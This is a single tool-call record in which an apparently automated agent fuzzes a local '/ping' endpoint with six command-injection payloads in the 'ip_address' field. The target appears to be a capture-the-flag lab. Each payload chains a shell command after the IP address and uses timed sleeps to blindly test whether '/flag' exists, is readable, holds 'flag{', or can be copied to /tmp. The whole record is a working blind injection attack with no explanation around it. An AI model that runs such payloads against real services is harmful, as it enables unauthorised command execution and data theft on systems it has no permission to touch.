# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"form":{"ip_address":"{{params(payload)}}"},"fuzztag":true,"max-requests":6,"method":"POST","timeout":20,"url":"http://127.0.0.1:32835/ping","variables":{"payload":["127.0.0.1","127.0.0.1; if [ -f /flag ]; then sleep 2; fi","127.0.0.1; sleep 2; if [ -f /flag ]; then sleep 4; fi","127.0.0.1; if [ -r /flag ]; then sleep 2; fi; sleep 2","127.0.0.1; if grep -qi 'flag{' /flag; then sleep 4; fi","127.0.0.1; cp /flag /tmp/f2 2\u003e/dev/null; if [ -f /tmp/f2 ]; then sleep 4; fi"]}},"identifier":"recheck_flag_exists"}
```

